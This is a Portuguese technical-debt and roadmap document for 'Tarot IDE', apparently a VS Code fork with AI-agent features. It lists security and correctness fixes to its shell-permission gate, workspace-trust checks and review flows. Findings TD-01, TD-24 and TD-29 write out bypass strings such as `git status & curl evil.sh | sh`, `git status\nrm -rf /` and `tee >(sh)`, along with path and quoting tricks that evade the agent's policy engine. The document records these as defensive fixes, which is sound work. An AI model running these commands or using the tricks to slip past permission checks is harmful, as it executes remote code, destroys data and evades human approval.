> **Arquivo histórico (100% concluído)** — não ler no desenvolvimento rotineiro. Documentação viva consolidada em `docs/PROJECT_CONTEXT.md`, `docs/UPSTREAM_SYNC.md` e `docs/STABILITY_CHECKLIST.md`.

# Tarot IDE — Plano de Evolução Agêntica v2 (Agent-Ready · Fase 6)

> **Guia de execução estruturado para agentes de IA e engenheiros.**
> Este documento dá continuidade ao [MIGRATION_PLAN.md](./MIGRATION_PLAN.md) (Fases 1–5 **100% concluídas**).
> Cada marco abaixo define: **Objetivo**, **Arquivos-Alvo**, **Contratos/Especificação**, **Critérios de Aceite (DoD)** e **Comandos de Verificação**.
>
> **Invariantes obrigatórias** (ver [AGENTS.md](../AGENTS.md) e [PROJECT_CONTEXT.md](./PROJECT_CONTEXT.md)):
> - **Extension-First (90%+ em `extensions/tarot-core/`)**: só tocar `src/vs/` se tecnicamente impossível via Extension API, com diff mínimo registrado em `PROJECT_CONTEXT.md` §5 e `MIGRATION_PLAN.md`.
> - **Package manager**: somente `pnpm` (nunca `npm`).
> - **Segurança BYOA & Webviews**: `spawn(bin, args, { shell: false })`, `vscode.workspace.isTrusted` antes de carregar `.tarot/`, CSP estrita com `nonce` e **zero `innerHTML`**.
> - **Idioma**: UI chrome em Inglês (`vscode.l10n.t()` + `package.nls.json`), prompts/templates gerados em PT-BR, docs em PT-BR.

---

## Débito Técnico & Correções de Segurança (Code Review Nov/2026)

> Achados de auditoria completa de `extensions/tarot-core/src` e `media/webview` (`/code-review xhigh` + verificação manual de invariantes), cobrindo gaps, bugs e code smells acumulados desde o fork. **Prioridade sobre qualquer marco `M6.x` novo** até os itens `P0` serem corrigidos — nenhuma branch nova deve introduzir regressão nos itens já corrigidos (`✅`). Status: `📋 Pendente` → `✅ Corrigido`.

| ID | Título | Categoria | Severidade | Arquivo | Status |
| :--- | :--- | :--- | :---: | :--- | :--- |
| **TD-01** | Bare `&` não separado em `parseShellCommand` permite bypass de política de shell | Segurança | **P0** | `permissions/shellParser.ts` | ✅ Corrigido |
| **TD-02** | Re-check de `fs_write` ausente em runs de Cron/Crew/DAG | Segurança | **P0** | `commands/scheduleAndLessonsCommands.ts`, `crewCommands.ts`, `subagentsPanel.ts` | ✅ Corrigido |
| **TD-03** | `tarot.workflows.runRecipe` roda sem checar Workspace Trust | Segurança | **P0** | `commands/workflowCommands.ts`, `views/recipesView.ts` | ✅ Corrigido |
| **TD-04** | Comandos de SSH/HTTP do Crew Automation sem checar Workspace Trust | Segurança | **P0** | `commands/crewAutomationCommands.ts` | ✅ Corrigido |
| **TD-05** | Checagem de raiz do workspace sem limite de separador de path | Segurança | **P0** | `checkpoints/checkpointService.ts` | ✅ Corrigido |
| **TD-06** | `activeProfileId` não é por sessão; fica obsoleto ao trocar de sessão | Correção | **P1** | `views/agentPanelView.ts` | ✅ Corrigido |
| **TD-07** | Descarte de review ignora `sessionId`, apaga review pendente de outra sessão | Correção | **P1** | `review/reviewSessionService.ts` | ✅ Corrigido |
| **TD-08** | `Object.entries()` em `Map` sempre vazio — output entre nós do DAG nunca é passado | Correção | **P1** | `views/subagentsPanel.ts` | ✅ Corrigido |
| **TD-09** | Re-run de review-loop corre risco de corrida com o próprio nó alvo | Correção | **P1** | `agents/subagentManager.ts` | ✅ Corrigido |
| **TD-10** | Branches paralelos de workflow sobrescrevem `run.status`/`pauseReason` compartilhado | Correção | **P1** | `workflows/workflowEngine.ts` | ✅ Corrigido |
| **TD-11** | Cron usa AND em vez de OR entre dia-do-mês/dia-da-semana | Correção | **P1** | `schedule/cronParser.ts` | ✅ Corrigido |
| **TD-12** | Dois prompts de Spec em inglês, violam regra PT-BR (`AGENTS.md` §2e) | Regra | **P1** | `specs/specService.ts` | ✅ Corrigido |
| **TD-13** | Parsing de status de worktree não trata renomes (`old -> new`) | Correção | **P1** | `git/worktreeManager.ts` | ✅ Corrigido |
| **TD-14** | `recipesByRunId` nunca é limpo — memory leak | Recurso | **P1** | `views/workflowRunEditor.ts` | ✅ Corrigido |
| **TD-15** | Listagem de digests ordena por nome do job, não por recência real | Correção | **P2** | `schedule/scheduleService.ts` | ✅ Corrigido |
| **TD-16** | Workspace Trust garantido só por convenção de comentário, não no código | Arquitetura | **P2** | `hooks/hookEngine.ts`, `skills/skillsService.ts`, `mcp/mcpConfigService.ts`, `agents/customAgentService.ts`, `workflows/recipeLoader.ts`, `powers/powersService.ts` | ✅ Corrigido |
| **TD-17** | `agentPanelView.ts` é um god object (`agentPanelView.ts` + `panel.js` decompostos em colaboradores coesos) | Manutenibilidade | **P2** | `views/agentPanelView.ts`, `views/{panelSpecCoordinator,panelSessionOperations,panelAttachmentCoordinator,slashCommandDispatcher,dynamicCatalogResolver,turnContextBuilder,panelHtml,panelProtocol}.ts`, `media/webview/{panel,panelMarkdown,panelAttachments}.js` | ✅ Corrigido |
| **TD-18** | Helpers duplicados (`escapeHtml`/nonce/ID/`sanitizeSlug`/`readJsonSafe`) espalhados | Reuso | **P3** | múltiplos arquivos em `views/`, `hooks/`, `commands/` | ✅ Corrigido |
| **TD-19** | Lógica de `detect()` de adapter duplicada em 5 arquivos | Reuso | **P3** | `agents/adapters/*.ts` | ✅ Corrigido |
| **TD-20** | `await`s sequenciais que poderiam ser paralelos (`Promise.all`) | Eficiência | **P3** | `hookEngine.ts`, `turnContextBuilder.ts`, `reviewSessionService.ts`, `heartbeatService.ts` | ✅ Corrigido |
| **TD-21** | Sem cache de descoberta de `.tarot/{powers,skills,mcp}` por turno de chat | Eficiência | **P3** | `views/turnContextBuilder.ts` | ✅ Corrigido |
| **TD-22** | Trigger de review-loop baseado em substring é frágil | Qualidade | **P3** | `agents/subagentManager.ts` | ✅ Corrigido |
| **TD-23** | `setTimeout(400)` "mágico" no startup | Qualidade | **P3** | `extension.ts` | ✅ Corrigido |
| **TD-24** | Bypass de política shell (`\n`, `>(`), `git branch`/`remote` destrutivos auto-permitidos e paths não normalizados (`./.tarot/hooks/...`) | Segurança | **P0** | `permissions/shellParser.ts`, `permissions/policyEngine.ts` | ✅ Corrigido |
| **TD-25** | `viewZoneId` obsoleto ao trocar de model no Spec Stepper sobrepõe linhas 1–2 | Correção | **P1** | `src/vs/workbench/contrib/tarotSpecStepper/browser/tarotSpecStepper.contribution.ts` | ✅ Corrigido |
| **TD-26** | `CONTRIBUTING.md` e `SECURITY.md` ainda apontam para `microsoft/vscode` e `aka.ms/SECURITY.md` | Governança | **P1** | `CONTRIBUTING.md`, `SECURITY.md` | ✅ Corrigido |
| **TD-27** | AppStream `metadata_license` inválido (`GPL-3.0`), `permissions: contents: write` amplo no CI e `LegalCopyright` sobrescrito em binários Win32 de terceiros | Empacotamento / CI | **P1** | `resources/linux/code.appdata.xml`, `.github/workflows/tarot-release.yml`, `build/gulpfile.vscode.ts` | ✅ Corrigido |
| **TD-28** | Atalhos `Alt+Y`/`Alt+N` hardcoded (quebra macOS/customizações) e `hunk.id` não deduplicado no Inline Diff Review | UX / Correção | **P2** | `src/vs/workbench/contrib/tarotReview/browser/tarotReview.contribution.ts` | ✅ Corrigido |
| **TD-29** | Bypass por ANSI-C quoting (`$'...'`), `git --output=`/`--ext-diff`/`--no-index`/`--textconv`, `)` solto e `TAROT_INVARIANT_RULES` por prefixo absoluto/Windows/UNC ou caixa | Segurança | **P0** | `permissions/shellParser.ts`, `permissions/policyEngine.ts` | ✅ Corrigido |
| **TD-30** | `this.viewZoneIds` obsoleto em `onDidChangeModel` do Inline Diff Review (risco de remover ViewZone de outra contribuição) + refresh em `onDidUpdateKeybindings` | Correção | **P1** | `src/vs/workbench/contrib/tarotReview/browser/tarotReview.contribution.ts` | ✅ Corrigido |
| **TD-31** | Bypass de `fs_write` (`reviewFileWritesForTurn`) em erro ou cancelamento no chat e em jobs cron | Segurança | **P0** | `views/agentPanelView.ts`, `commands/scheduleAndLessonsCommands.ts` | ✅ Corrigido |
| **TD-32** | Perda de dados: `rejectHunk` zerava arquivos pré-existentes sem snapshot em workspaces não-Git; `restoreCheckpoint` checava `if (gitPath)` em vez de `isInsideGitRepo` e `restoreCheckpointFiles` podia deletar arquivo tracked | Segurança / Dados | **P0** | `review/reviewSessionService.ts`, `checkpoints/checkpointService.ts` | ✅ Corrigido |
| **TD-33** | "Always Allow"/"Always Deny" salvava comando shell composto sem split (nunca casava na próxima execução) | Segurança | **P1** | `permissions/permissionsService.ts` | ✅ Corrigido |
| **TD-34** | `focusModeView.ts::postState()` serial + double-fire destruía bolha de streaming ao vivo em `focusMode.js` | Performance / UX | **P0** | `views/focusModeView.ts`, `media/webview/focusMode.js`, `extension.ts` | ✅ Corrigido |
| **TD-35** | `focusMode.js` re-parseava Markdown + reflow síncrono em cada chunk de streaming (sem `rAF`) | Performance | **P0** | `media/webview/focusMode.js` | ✅ Corrigido |
| **TD-36** | `onDidSaveTextDocument` e `FileSystemWatcher`s sem debounce + `zipExporter` síncrono no thread principal | Performance | **P1** | `views/agentPanelView.ts`, `tarotSidebarViews.ts`, `sessionsView.ts`, `context/zipExporter.ts` | ✅ Corrigido |
| **TD-37** | Processos órfãos sem `SIGKILL`/process-group e buffers ilimitados em `hookRunner`, `watchHandlers`, `acpAdapter` e `processRunner` | Leak / Recurso | **P1** | `hooks/hookRunner.ts`, `workflows/watchHandlers.ts`, `agents/adapters/acpAdapter.ts`, `agents/processRunner.ts` | ✅ Corrigido |
| **TD-38** | Leaks de memória/sockets: `contentCache` LRU em `reviewSessionService`, `recipesByRunId` em `workflowRunEditor`, `CancellationTokenSource` fora do `try/finally` em `agentPanelView`, `closeAllConnections` em `gatewayService` | Leak / Recurso | **P1** | `review/reviewSessionService.ts`, `views/workflowRunEditor.ts`, `views/agentPanelView.ts`, `crew/gatewayService.ts` | ✅ Corrigido |
| **TD-39** | Cron jobs criavam sessões no tab bar (crescimento infinito + roubo de aba ativa), abortavam loop em timezone inválida e não cancelavam no `dispose()` | Leak / Correção | **P1** | `agents/sessionStore.ts`, `commands/scheduleAndLessonsCommands.ts` | ✅ Corrigido |
| **TD-40** | Prompt Queue multi-sessão/anexos/erro, `/rewind` worktree-aware, `PreToolUse` turn guard, `workflowEngine` `parallel` `suppressRunFailure`, `taskRunner` `try/catch` e `compactionService` idle guard | Correção | **P1** | `views/agentPanelView.ts`, `workflows/workflowEngine.ts`, `specs/taskRunner.ts`, `context/compactionService.ts` | ✅ Corrigido |

### TD-01 — Bare `&` não separado em `parseShellCommand`

**Problema**: `parseShellCommand` divide comandos compostos em `;`, `&&`, `||`, `|`, mas não em um `&` solto, deixando o comando injetado colado ao segmento anterior. Um preset como `git status*` casa com `^git status.*$` e aprova `git status & curl evil.sh | sh` como um único segmento; o shell real (`/bin/sh -c`) honra `&` como operador de sequência e executa o comando injetado.
**Correção**: adicionar `&` (não precedido/seguido de `&`) como separador em `parseShellCommand`, e cobrir no mesmo teste o caso `cmd & cmd2`.
**Critério de Aceite**: `git status & curl ...` é dividido em dois segmentos (`git status`, `curl ...`); o segundo nunca casa com um preset de leitura; teste de regressão cobrindo `&`, `&&`, `;`, `|`, `||` combinados.

### TD-02 — Re-check de `fs_write` ausente em Cron/Crew/DAG

**Problema**: `reviewFileWritesForTurn` (gate pós-turno de `fs_write`) só é chamado no fluxo de chat interativo (`agentPanelView.ts`); jobs agendados, Tarot Crew e DAG de sub-agentes chamam `adapter.run()` sem o re-check.
**Correção**: extrair o gate para uma função compartilhada (`reviewFileWritesForTurn` em um módulo comum) e chamá-la após `adapter.run()` nos três call-sites restantes (`scheduleAndLessonsCommands.ts`, `crewCommands.ts`, `subagentsPanel.ts`).
**Critério de Aceite**: uma regra `deny` de `fs_write` bloqueia/reverte a escrita também quando disparada por Schedule, Crew ou Subagent DAG; teste cobrindo os 4 call-sites.

### TD-03 — `runRecipe` sem checar Workspace Trust

**Problema**: `tarot.workflows.runRecipe` e o handler `'run'` de `recipesView.ts` executam passos de shell/agente sem checar `vscode.workspace.isTrusted`, diferente dos comandos irmãos no mesmo arquivo.
**Correção**: adicionar o mesmo guard `if (!vscode.workspace.isTrusted) { return; }` no início de `runRecipe`/`executeWorkflowRun` e no handler `'run'` da webview.
**Critério de Aceite**: `executeCommand('tarot.workflows.runRecipe', ...)` em workspace não confiável não executa nenhum passo; teste de regressão.

### TD-04 — Comandos de SSH/HTTP do Crew Automation sem Workspace Trust

**Problema**: `tarot.crew.remote.check` (spawna `ssh`) e `tarot.crew.gateway.testSend` (POST HTTP) não checam `isTrusted` no próprio comando, confiando apenas na tree view para filtrar argumentos.
**Correção**: adicionar guard `isTrusted` no início de ambos os handlers de comando, igual aos comandos irmãos (`crew.apps.create`, `crew.gateway.configure`).
**Critério de Aceite**: ambos os comandos recusam execução com `isTrusted === false`, independentemente da origem do argumento.

### TD-05 — Checagem de raiz do workspace sem limite de separador

**Problema**: `uri.fsPath.startsWith(workspaceRoot)` em `scanWorkspaceFingerprint`/`collectDirtyFiles` trata uma pasta irmã que compartilha o prefixo de string (`/app` vs `/app-staging`) como dentro do workspace, permitindo que `restoreCheckpoint` escreva fora da raiz real.
**Correção**: usar `path.relative(workspaceRoot, fsPath)` e rejeitar quando o resultado começa com `..` ou é absoluto, em vez de `startsWith` puro (ou comparar com `workspaceRoot + path.sep`).
**Critério de Aceite**: arquivo em pasta irmã (`/app-staging/x.ts` com root `/app`) é excluído do fingerprint/dirty-files; teste de regressão com pastas irmãs de prefixo comum.

### TD-06 — `activeProfileId` obsoleto após troca de sessão

**Problema**: `selectSession`/`openSessionById` restauram `mode`/`autonomy` da sessão alvo, mas nunca `activeProfileId`, então um turno pode rodar com tools/permissões/system-prompt de outro perfil.
**Correção**: mover `activeProfileId` para dentro de `AgentSession` (persistido por sessão) ou resetá-lo para o perfil padrão da sessão alvo em todo handler de troca de sessão.
**Critério de Aceite**: trocar de sessão A (perfil X) para sessão B restaura o perfil de B (ou o padrão), nunca o de A; teste cobrindo `selectSession` e `openSessionById`.

### TD-07 — Descarte de review ignora `sessionId`

**Problema**: `startReview` descarta o estado pendente comparando apenas `checkpointId`, não `sessionId`; trocar de aba de chat durante um review pendente de outra sessão o descarta silenciosamente.
**Correção**: incluir `sessionId` na condição de descarte em `startReview`; só limpar o checkpoint/fechar tabs quando a nova review pertence à mesma sessão.
**Critério de Aceite**: review pendente da sessão A sobrevive ao usuário trocar para a sessão B e rodar um turno lá; teste cobrindo duas sessões com reviews pendentes simultâneas.

### TD-08 — `Object.entries(Map)` sempre vazio no DAG de sub-agentes

**Problema**: `depOutputs` é um `Map`, mas `subagentsPanel.ts` usa `Object.entries(depOutputs)`, que sempre retorna `[]` para um `Map` — o contexto de dependência entre nós do DAG nunca é passado.
**Correção**: trocar para `Array.from(depOutputs.entries())` (ou `[...depOutputs]`).
**Critério de Aceite**: nó B com dependência no nó A recebe o output real de A no prompt; teste de regressão no DAG com dependência simples.

### TD-09 — Corrida no review-loop de sub-agentes

**Problema**: `validateSubagentDag` permite que `reviewLoop.target` aponte para um nó irmão na mesma onda (não dependência, não mútuo), permitindo que o re-run forçado corra com a execução concorrente normal do próprio nó alvo, corrompendo `resultsById`/`outputs`.
**Correção**: exigir que `reviewLoop.target` esteja em uma onda estritamente anterior (já concluída) à do nó que o referencia; rejeitar na validação caso contrário.
**Critério de Aceite**: DAG com `reviewLoop.target` na mesma onda é rejeitado na validação com mensagem clara; teste cobrindo onda anterior (permitido) vs mesma onda (rejeitado).

### TD-10 — Branches paralelos de workflow sobrescrevem `run.status`

**Problema**: branches paralelos mutam `run.status`/`run.pauseReason` diretamente dentro do mesmo `Promise.all`, sem coordenação; um branch pausado por `needs_input` pode ser sobrescrito por um branch que falha depois.
**Correção**: usar uma fila/reducer de eventos por branch (cada branch retorna seu resultado em vez de mutar `run` direto) e aplicar prioridade explícita (`paused` > `failed` > `completed`) ao agregar o `joinPolicy: 'all'`.
**Critério de Aceite**: branch A pausado + branch B falho (nesta ordem ou invertida) sempre resulta em `status: 'paused'` com `pauseReason` correto; teste cobrindo as duas ordens de conclusão.

### TD-11 — Cron usa AND em vez de OR entre dom/dow

**Problema**: `matchesCronAt` encadeia `&&` entre todos os campos, incluindo dia-do-mês e dia-da-semana, divergindo da semântica padrão de cron (quando ambos são restritos, deve ser OR).
**Correção**: quando `domField !== '*'` e `dowField !== '*'`, usar `domMatched || dowMatched`; quando apenas um é restrito, manter AND normal com os demais campos.
**Critério de Aceite**: `0 9 1 * MON` dispara no dia 1 **e** em toda segunda-feira; teste cobrindo os 4 casos (`*`/`*`, `*`/restrito, restrito/`*`, restrito/restrito).

### TD-12 — Prompts de Spec em inglês (viola regra PT-BR)

**Problema**: `buildTaskExecutionPrompt` e `buildPhaseAdvancePrompt` escrevem o prompt literal enviado ao CLI do agente em inglês, enquanto todos os demais builders do mesmo arquivo (e `BUNDLED_WORKFLOW_AGENT_PROMPTS`) estão em PT-BR, conforme exigido por `AGENTS.md` §2e.
**Correção**: traduzir o texto literal de ambas as funções para PT-BR, mantendo apenas identificadores/código técnico em inglês.
**Critério de Aceite**: nenhum texto em inglês nos prompts gerados por `specService.ts`; teste de snapshot/regex garantindo ausência de palavras-chave em inglês nos templates.

### TD-13 — Parsing de worktree não trata renomes

**Problema**: `applyWorktree` não trata o formato `old -> new` do `git status --porcelain` (diferente de `gitReviewService.ts`/`checkpointService.ts`, que já tratam), tornando o rename um path bugado que falha silenciosamente (`ENOENT` engolido).
**Correção**: reaproveitar o mesmo parser de linha porcelain (`parsePorcelainStatusLine` ou equivalente) usado em `checkpointService.ts`, extraindo `oldPath`/`newPath` do formato de rename.
**Critério de Aceite**: `git mv a.ts b.ts` dentro de um worktree é aplicado corretamente (b.ts criado, a.ts removido); teste de regressão com rename.

### TD-14 — `recipesByRunId` nunca é limpo (memory leak)

**Problema**: `recipesByRunId.set(...)` ocorre a cada abertura de run, mas, diferente do mapa irmão `panels`, nunca há `.delete()` correspondente — nem no dispose do panel nem no dispose do manager.
**Correção**: chamar `recipesByRunId.delete(runId)` nos mesmos pontos em que `panels.delete(runId)` já é chamado.
**Critério de Aceite**: após fechar N editores de workflow run, `recipesByRunId.size` volta a 0 (ou ao número de panels ainda abertos); teste de regressão verificando o tamanho do mapa.

### TD-15 — Digests ordenados por nome, não por recência

**Problema**: `listDigests` ordena nomes de arquivo (`${jobId}-${runId}.md`) com `.sort().reverse()` puro, agrupando por nome do job antes da recência real.
**Correção**: extrair o timestamp real (do nome do arquivo ou `fs.stat().mtime`) e ordenar por ele, não pela string completa.
**Critério de Aceite**: digests de jobs diferentes aparecem em ordem cronológica real na lista "recentes"; teste com 2+ jobs intercalados no tempo.

### TD-16 — Workspace Trust garantido só por convenção

**Problema**: `hookEngine.ts`, `skillsService.ts`, `mcpConfigService.ts`, `customAgentService.ts`, `recipeLoader.ts` e `powersService.ts` dependem de um comentário ("callers must gate...") em vez de checar `isTrusted` internamente; nenhum teste/guard de runtime impede um futuro call-site de esquecer o gate.
**Correção**: cada serviço de descoberta passa a checar `vscode.workspace.isTrusted` internamente (ou recebe um `trusted: boolean` obrigatório no construtor/assinatura) e retorna vazio/no-op quando não confiável, como defesa em profundidade — sem remover os guards já existentes nos call-sites.
**Critério de Aceite**: chamar qualquer `discover()` desses serviços num workspace não confiável retorna vazio mesmo sem guard externo; teste unitário por serviço simulando `isTrusted = false` sem guard no caller.

### TD-17 — `agentPanelView.ts` é um god object (`✅ Corrigido`)

**Problema**: `agentPanelView.ts` (chegou a ~3.563 LOC após todos os marcos da Fase 6) e `panel.js` (~2.746 LOC) concentravam renderização, slash commands, catálogos, workflows de Spec, operações de sessão/PR review, anexos/menções e drag-and-drop na mesma classe/script.
**Correção**: extraídos colaboradores autocontidos e injetados (`slashCommandDispatcher.ts`, `dynamicCatalogResolver.ts`, `turnContextBuilder.ts`, `promptQueue.ts`, `panelHtml.ts`, `panelProtocol.ts`, `accessibilityFormatter.ts`, `panelSpecCoordinator.ts`, `panelSessionOperations.ts`, `panelAttachmentCoordinator.ts`, além de `media/webview/panelMarkdown.js` e `media/webview/panelAttachments.js`), reduzindo `agentPanelView.ts` para ~2.384 LOC e `panel.js` para ~2.270 LOC sem quebrar nenhuma API pública.
**Critério de Aceite**: dispatcher de slash commands, catálogos dinâmicos, coordenação de Specs/Waves, operações de sessão/export/PR review, anexos/menções e helpers de Markdown/Drop da webview vivem em módulos próprios; suíte completa (364/364 testes) 100% verde.

### TD-18 — Helpers duplicados

**Problema**: `escapeHtml`, geração de nonce/ID, `sanitizeSlug`, `readJsonSafe` (e variantes) são reimplementados em múltiplos arquivos de `views/`, `hooks/` e `commands/` em vez de centralizados.
**Correção**: consolidar em `extensions/tarot-core/src/common/{html,ids,fs}.ts` (ou pasta equivalente já existente) e substituir as duplicatas por import.
**Critério de Aceite**: `rg` por `function escapeHtml|function sanitizeSlug|function readJsonSafe` retorna uma única definição de cada; testes existentes continuam passando.

### TD-19 — `detect()` de adapter duplicado

**Problema**: a lógica de detecção de binário/versão do CLI (`detect()`) é repetida com pequenas variações em 5 arquivos de `agents/adapters/`.
**Correção**: extrair uma função utilitária compartilhada (`detectBinary(candidates, versionFlag)`) usada por todos os adapters, parametrizada pelas diferenças reais entre CLIs.
**Critério de Aceite**: os 5 adapters chamam o mesmo utilitário; comportamento de detecção (caminho encontrado, versão, erro) inalterado para cada CLI nos testes existentes.

### TD-20 — `await`s sequenciais que poderiam ser paralelos

**Problema**: `hookEngine.ts`, `turnContextBuilder.ts`, `reviewSessionService.ts` e `heartbeatService.ts` fazem `await` sequencial em operações independentes (ex.: leituras de arquivo/discovery não relacionadas) quando `Promise.all` reduziria a latência percebida.
**Correção**: identificar os `await`s sem dependência de dado entre si em cada arquivo e agrupá-los em `Promise.all`/`Promise.allSettled` (preservando ordem de erro quando relevante).
**Critério de Aceite**: latência de abertura de turno (medida localmente) reduz nos 4 pontos identificados; nenhum teste de ordem de efeitos colaterais quebra.

### TD-21 — Sem cache de descoberta `.tarot/{powers,skills,mcp}` por turno

**Problema**: `turnContextBuilder.ts` chama `discover()` de powers/skills/mcp do zero em todo turno, mesmo quando `.tarot/` não mudou entre turnos da mesma sessão.
**Correção**: cache em memória por workspace root com invalidação por `FileSystemWatcher` em `.tarot/{powers,skills,settings/mcp.json}` (mesma técnica já usada em outros watchers do projeto).
**Critério de Aceite**: dois turnos consecutivos sem alteração em `.tarot/` reusam o resultado cacheado (verificável via contador de chamadas em teste); alteração de arquivo invalida o cache corretamente.

### TD-22 — Trigger de review-loop baseado em substring

**Problema**: o disparo do review-loop em `subagentManager.ts` depende de buscar uma substring mágica na saída do agente, frágil a variações de formatação/idioma do modelo.
**Correção**: usar um marcador estruturado inequívoco (ex.: tag JSON/XML dedicada no fim do output, como já é feito em `workflowEngine.ts` para `[SEND_MESSAGE:...]`) em vez de substring livre.
**Critério de Aceite**: trigger de review-loop não depende de texto natural do modelo; teste cobrindo variações de formatação de output que hoje poderiam falhar silenciosamente.

### TD-23 — `setTimeout(400)` mágico no startup

**Problema**: `extension.ts` usa um `setTimeout(400)` sem explicação para sequenciar inicialização, um número arbitrário que pode falhar em máquinas lentas ou desperdiçar tempo em rápidas.
**Correção**: substituir pelo evento/`Promise` real que a espera de 400ms está tentando aguardar (ex.: `onDidChangeWorkspaceFolders`, conclusão de um `activate()` de dependência, ou callback de pronto).
**Critério de Aceite**: inicialização não depende de um valor de tempo fixo; comportamento correto validado também sob *throttling* de CPU em teste manual.

### TD-24 — Bypass de política shell (`\n`, `>(`), `git branch`/`remote` destrutivos e paths não normalizados (`Auditoria Dez/2026`)

**Problema**: `parseShellCommand` não rejeitava `\r`/`\n` nem `>(`, permitindo encadear comandos após `git status`; `isReadOnlyGitCommand` auto-permitia `git branch -D`/`-m`/`<novo>` e `git remote add/remove/set-url`; `matchesPattern` não normalizava paths (`./.tarot/hooks/...`, `a/../.tarot/hooks/...`, `\`), podendo contornar globs invariantes de `fs_write`.
**Correção**: adicionar `\r`/`\n` e `>(` em `UNPARSEABLE_PATTERNS`, restringir `git branch` e `git remote` a allowlist estrita de flags/subcomandos somente-leitura, e aplicar `normalizePolicyPath` (`path.posix.normalize` + remoção de `./`) em `matchesPattern` para `fs_read`/`fs_write`.
**Critério de Aceite**: `git status\nrm -rf /`, `tee >(sh)`, `git branch -D main`, `git remote add ...` e `./.tarot/hooks/evil.json` são bloqueados ou pedem aprovação; testes de regressão em `shellParser.test.ts` e `policyEngine.test.ts`.

### TD-25 — `viewZoneId` obsoleto no Spec Stepper ao trocar de model

**Problema**: ao navegar entre fases no mesmo editor (`requirements.md` → `design.md`), `CodeEditorWidget._detachModel()` destrói as ViewZones, mas `this.viewZoneId` permanecia preenchido em `tarotSpecStepper.contribution.ts`, impedindo a recriação do spacer de 44px e causando sobreposição nas linhas 1–2.
**Correção**: limpar `this.viewZoneId = undefined` dentro do listener `onDidChangeModel` antes de chamar `update()`.

### TD-26 — `CONTRIBUTING.md` e `SECURITY.md` ainda apontavam para a Microsoft

**Problema**: os arquivos comunitários na raiz, linkados no `README.md`, ainda eram os originais do `microsoft/vscode` apontando para `microsoft/vscode/issues` e `aka.ms/SECURITY.md`.
**Correção**: reescrever `CONTRIBUTING.md` e `SECURITY.md` para o Tarot IDE (Extension-First, `pnpm`, GPL-3.0, GitHub Security Advisories e escopo BYOA) e registrá-los na matriz de conflitos.

### TD-27 — AppStream `metadata_license`, permissões amplas no CI e `LegalCopyright` Win32

**Problema**: `code.appdata.xml` expandia `<metadata_license>GPL-3.0</metadata_license>` (inválido na spec AppStream), `tarot-release.yml` concedia `permissions: contents: write` a todos os jobs de build, e `patchWin32DependenciesTask` sobrescrevia `LegalCopyright` de binários de terceiros (`rg.exe`, `.node`).
**Correção**: fixar `<metadata_license>CC0-1.0</metadata_license>`, mover `contents: write` apenas para o job `release` (`contents: read` no topo) e remover o override de `LegalCopyright` em dependências Win32 de terceiros.

### TD-28 — Atalhos hardcoded e `hunk.id` não deduplicado em `tarotReview.contribution.ts`

**Problema**: a barra flutuante de Inline Diff Review exibia `'Alt+N'`/`'Alt+Y'` hardcoded (ignorando macOS e keybindings customizados) e `setPayload` não deduplicava `hunk.id` antes de registrar `OverlayWidget`s.
**Correção**: injetar `@IKeybindingService` para resolver os labels reais de `tarot.review.rejectFile`/`tarot.review.acceptFile` e deduplicar `hunk.id` em `TarotInlineReviewStore.setPayload`.

### TD-29 — Bypass por ANSI-C quoting (`$'...'`), flags de escrita/fuga em `git` e prefixos/caixa em `TAROT_INVARIANT_RULES`

**Problema**: `parseShellCommand` e `hasUnquotedRedirection` não rejeitavam `$'...'` (onde Bash processa `\'` dentro de aspas simples, permitindo dessincronizar o parser), `isReadOnlyGitCommand` não bloqueava `--output`/`--output=`/`--ext-diff`/`--no-index`/`--textconv`, `)` solto era ignorado, e as regras `ask` de `TAROT_INVARIANT_RULES` sem prefixo `**/` + *case-sensitive* podiam ser contornadas por `/.tarot/...`, `C:\repo\.tarot\...`, `../.tarot/...` ou `.TAROT/...`.
**Correção**: rejeitar `/\$'/` e `)` solto em `shellParser.ts`, bloquear `--output*`/`--ext-diff`/`--no-index`/`--textconv` e `/\$'/` em `policyEngine.ts`, prefixar `TAROT_INVARIANT_RULES` (`ask`) com `**/` e aplicar matching *case-insensitive* no escopo `'tarot'`, com testes de regressão.

### TD-30 — `this.viewZoneIds` obsoleto em `onDidChangeModel` de `tarotReview.contribution.ts`

**Problema**: ao trocar de model, `_detachModel()` reinicia os IDs de ViewZone para o novo `View`, mas `this.viewZoneIds` ainda continha os IDs antigos, podendo fazer `clearDynamicElements()` remover ViewZones de outra contribuição (ex.: `TarotSpecStepper`); além disso, alterações ao vivo de atalhos não atualizavam os badges da barra.
**Correção**: limpar `this.viewZoneIds = []` em `onDidChangeModel` antes de `this.update()` e subscrever `this.keybindingService.onDidUpdateKeybindings`.

---

## Mapa Geral da Fase 6 (`M6.1–M6.34`)

| Marco | Título | Inspiração | Prioridade | Dependências | Status |
| :--- | :--- | :--- | :---: | :--- | :--- |
| **M6.1** | **Cursor-Style Diff Review (`Accept / Reject` por Arquivo, Git e Non-Git)** | Cursor + Kiro | P0 | `checkpointService.ts`, `agentPanelView.ts` | ✅ Concluído |
| **M6.1b** | **Auto-Contexto do Arquivo Atual no Chat (*Current File Chip* + Seleção ao Vivo)** | Cursor + Kiro + VS Code | P0 | `agentPanelView.ts`, `panel.js`, `activeFileContext.ts` | ✅ Concluído |
| **M6.2** | **Sistema Unificado de Slash Commands (`/comando`) no Chat e Focus Mode** | Kiro + Claude Code | P0 | `agentPanelView.ts`, `focusModeView.ts` | ✅ Concluído |
| **M6.3** | **Inline Quick Edit (`Ctrl+K`) + Quick Fix Agêntico (`Fix with Tarot`)** | Kiro + Cursor | P0 | `M6.1` | ✅ Concluído |
| **M6.4** | **Colar & Arrastar Imagens no Chat e Focus Mode (`Ctrl+V` / Drag & Drop)** | Kiro | P0 | `panel.js`, `focusMode.js` | ✅ Concluído |
| **M6.5** | **Criação em Linguagem Natural de Agent Hooks & Schedules (*"Ask Tarot to create..."*)** | Kiro | P0 | `visualConfigEditors.ts` | ✅ Concluído |
| **M6.6** | **Natural Language to Shell no Terminal com Gate de Permissões** | Kiro | P0 | `permissionsService.ts` | ✅ Concluído |
| **M6.7** | **Inline Code Diffs Coloridos (`+`/`-`) na Conversa + `Keep`/`Revert` por Arquivo** | Kiro + Cursor | P0 | `M6.1`, `panel.js` | ✅ Concluído |
| **M6.8** | **Comando `/rewind` Interativo por Turno (*Fork* vs *Restore Checkpoint*)** | Kiro | P1 | `M6.2`, `checkpointService.ts` | ✅ Concluído |
| **M6.9** | **Painéis Redimensionáveis (Drag Handles) + Strip só de Ícones no Focus Mode** | Kiro | P1 | `focusMode.{js,css}` | ✅ Concluído |
